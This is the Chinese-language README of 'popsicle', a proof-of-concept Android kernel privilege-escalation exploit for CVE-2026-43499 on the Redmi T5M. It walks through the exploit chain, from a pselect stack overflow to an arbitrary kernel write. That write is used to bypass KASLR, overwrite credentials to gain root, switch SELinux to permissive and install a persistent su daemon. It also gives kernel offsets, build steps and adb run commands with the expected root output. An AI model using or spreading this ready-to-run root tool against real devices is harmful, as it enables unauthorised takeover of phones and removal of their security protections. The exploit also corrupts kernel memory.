# popsicle — CVE-2026-43499 Android 本地提权漏洞利用

`popsicle` 是 CVE-2026-43499 的 Android 本地权限提升（LPE）概念验证实现，面向
**Redmi T5M (dash)** 设备，平台 MT6991，内核 `Linux 6.6.118-android15`（GKI 6.6，
AArch64，4K 页，39-bit VA）。

漏洞根源是 `pselect()` 在复制 fd_set 时的栈溢出，配合 `futex_wait` 的
`rt_mutex_waiter` 栈布局重叠，最终形成**任意地址 8 字节写**原语，可用于：

- 泄露内核基址（KASLR bypass）；
- 将当前进程的 `cred` / `real_cred` 覆盖为 `init_cred` 获得 root；
- 通过 selinuxfs 将 SELinux 切换为 permissive；
- 安装嵌入式 su daemon，获得持久的 root shell 入口。

> **安全声明**：本项目仅用于安全研究与教育用途，禁止用于非法目的。使用本项目
> 造成的任何后果由使用者自行承担。详见 [LICENSE](LICENSE)。

---

## 目录

1. [已验证环境](#已验证环境)
2. [利用链概述](#利用链概述)
3. [目录结构](#目录结构)
4. [环境依赖](#环境依赖)
5. [Profile（物理地址检测）](#profile物理地址检测)
6. [生成 target.h](#生成-targeth)
7. [编译](#编译)
8. [运行](#运行)
9. [已知问题与限制](#已知问题与限制)
10. [调试现状](#调试现状)
11. [许可证](#许可证)

---

## 已验证环境

| 项 | 值 |
|---|---|
| CVE | CVE-2026-43499 |
| 设备 | Redmi T5M（代号 `dash`） |
| SoC | MT6991 |
| 内核 | `6.6.118-android15`（T5M 305 固件，GKI 6.6 AArch64） |
| 系统 | Android 15/16（需满足 pselect/futex 布局） |
| 内存布局 | 4K 页，39-bit VA，`KIMAGE_TEXT_BASE = 0xffffffc080000000` |
| 上游参考 | 原版 popsicle（`6.12.23-android16`，小米 17 Pro Max） |

> 使用相同 GKI 6.6 布局的机型理论上可复用，但结构体偏移（`target.h`）需要针对
> 目标固件重新生成并验证，**不要直接跨固件使用**。

---

## 利用链概述

```
pselect() fdset 栈溢出
   │ 覆盖 futex_wait 栈上的 rt_mutex_waiter 局部变量
   ▼
伪造 rb-tree（红黑树）waiter 节点
   │ 触发 rb_insert_color() 树旋转 → 受控的 8 字节写
   ▼
┌─────────────┬─────────────────────────────────────────────┐
│ SLIDE 阶段  │ 把内核函数指针写入 boot_id 数据缓冲区，      │
│ (KASLR)     │ 通过 /proc/sys/kernel/random/boot_id 读出，  │
│             │ 计算 stext（内核基址 / KASLR slide）          │
├─────────────┼─────────────────────────────────────────────┤
│ 写原语阶段  │ shape=1：parent=target-8; right=value; left=0│
│             │ 经 rt_mutex_enqueue_pi + rb_insert_color     │
│             │ 向任意内核地址写 8 字节                       │
├─────────────┼─────────────────────────────────────────────┤
│ 提权        │ 写 current->cred / real_cred = &init_cred   │
│             │ → uid=0 root                                │
├─────────────┼─────────────────────────────────────────────┤
│ SELinux     │ 写 /sys/fs/selinux/enforce = 0 → permissive │
├─────────────┼─────────────────────────────────────────────┤
│ su daemon   │ 安装到 /apex/com.android.virt/bin/su        │
│             │ socket: /data/local/tmp/temp_su.sock        │
└─────────────┴─────────────────────────────────────────────┘
```

### 关键内核符号（`target.h`，镜像相对偏移示例）

```text
INIT_CRED_OFF             0x02150788
SELINUX_STATE_OFF         0x0237a378
SLIDE_NFULNL_LOGGER_OFF   0x02132278
SLIDE_LOGGERS_0_1_OFF     0x021321c0
SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x02259c60
TASK_CRED_OFF             0x820
TASK_REAL_CRED_OFF        0x818
```

具体地址由 [generate_target.py](generate_target.py) 依据 boot.img 内的 kallsyms/BTF
自动生成，切勿直接照抄。

---

## 目录结构

```text
popsicle/
├── README.md                  # 本文档
├── LICENSE                    # GNU AGPL v3 许可证全文
├── DEBUG_STATUS.md            # T5M 移植调试现状（App 闪退问题分析）
├── detect_offset.py           # 连接已 Root 设备检测 Profile 两个物理地址
├── generate_target.py         # 从 boot.img 生成 source/src/target.h
├── profile_popsicle.json      # 示例 Profile（popsicle 布局）
├── profile_dali.json          # 示例 Profile（dali 布局）
└── source/
    ├── Makefile               # Linux/macOS 构建入口
    ├── build_preload.bat      # Windows（NDK r27c）构建脚本
    └── src/
        ├── main.c             # 核心流程与入口
        ├── preload.c          # LD_PRELOAD 入口 + su 安装
        ├── su_daemon.c        # 嵌入式 su 守护进程
        ├── su_blob.S          # su 二进制嵌入汇编
        ├── slide.c            # SLIDE：KASLR 泄露
        ├── fops.c             # pselect fdset 写原语路由
        ├── pipe.c             # direct 写原语执行器（fork + SKB 堆风水）
        ├── util.c             # SKB payload / 堆页构造
        ├── common.h           # 公共定义
        ├── offset.h           # TARGET_CONFIG_H 桥接头
        ├── target.h           # 由 generate_target.py 生成的符号偏移
        └── kernelsnitch/      # futex/时间戳辅助头文件
```

---

## 环境依赖

| 工具 | 用途 |
|---|---|
| Python 3.8+ | 运行 `detect_offset.py` / `generate_target.py` |
| `llvm-objdump`（aarch64） | target 生成时反汇编提取偏移 |
| Android NDK r27c+（clang/lld） | 交叉编译 `preload.so` 与 su daemon |
| adb + 已 Root 的同固件设备 | 检测 Profile 物理地址 |
| `boot.img`（同固件） | 提取 kallsyms/BTF 生成 target |

---

## Profile（物理地址检测）

Profile 只包含两个需要从**同固件 Root 设备**确认的物理地址：

```json
{
  "p0_phys_offset": "0x80000000",
  "p0_kernel_phys_load": "0xc7800000"
}
```

连接已 Root 的 ADB 设备后直接检测：

```sh
python3 detect_offset.py
```

脚本会读取 `/proc/iomem` 中 `System RAM` 与 `Kernel code` 段，自动推导并校验
`p0_phys_offset`（1 GiB 对齐）与 `p0_kernel_phys_load`（页对齐）并写入输出。

---

## 生成 target.h

```sh
python3 generate_target.py \
  --boot boot.img \
  --profile profile_机型.json \
  -o source/src/target.h
```

产物 `source/src/target.h` 是编译必需的（缺失时 `make` 会明确报错）。

---

## 编译

### Linux / macOS（Makefile）

```sh
make -C source clean preload
```

NDK 无法自动发现时显式指定：

```sh
NDK_ROOT=/path/to/android-ndk make -C source clean preload
```

### Windows（NDK r27c）

修改 [build_preload.bat](source/build_preload.bat) 顶部的 `NDK` 路径后：

```bat
cd source
build_preload.bat
```

最终产物：

```text
source/build/bin/preload.so
```

> `source/build/` 为构建产物目录，已被 [.gitignore](.gitignore) 排除，不进入仓库。

---

## 运行

```sh
adb push source/build/bin/preload.so /data/local/tmp/preload.so
adb shell 'chmod 0644 /data/local/tmp/preload.so'
adb shell 'LD_PRELOAD=/data/local/tmp/preload.so /system/bin/true'
adb shell '/data/local/tmp/su -c id'
```

成功时可见：

```text
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
direct-root-summary root=1 id=1 su=1/... selinux=1->0 uid=0 euid=0 gid=0 egid=0
```

利用完成后设备可点亮、解锁并进入桌面，但存在下述已知行为。

---

## 已知问题与限制

- **新启动的 Android App 可能闪退**：利用完成后，新启动的 App 可能无法完成
  Framework 初始化而闪退；重启后恢复正常。原版 popsicle（6.12.23）同样存在此
  行为。
- **存在内核持久性损坏风险**：SLIDE 阶段会对内核 `.data`（boot_id 缓冲区、
  nf_logger 区）造成写坏，当前版本已实现 boot_id 写回恢复，其余损坏点的恢复仍在
  调试中。

---

## 调试现状

T5M 移植过程中"提权成功但 App 闪退"问题的完整根因分析、已实施的三轮修复、
待验证的诊断命令与后续计划，详见 **[DEBUG_STATUS.md](DEBUG_STATUS.md)**。

---

## 许可证

本项目以 **GNU Affero General Public License v3.0（AGPL-3.0）** 发布，完整文本见
[LICENSE](LICENSE)。

代码仅用于**安全研究与教育**目的；禁止任何形式的非法使用（包括但不限于未经授权
的设备入侵、恶意软件研发）。使用者须遵守所在地法律法规。
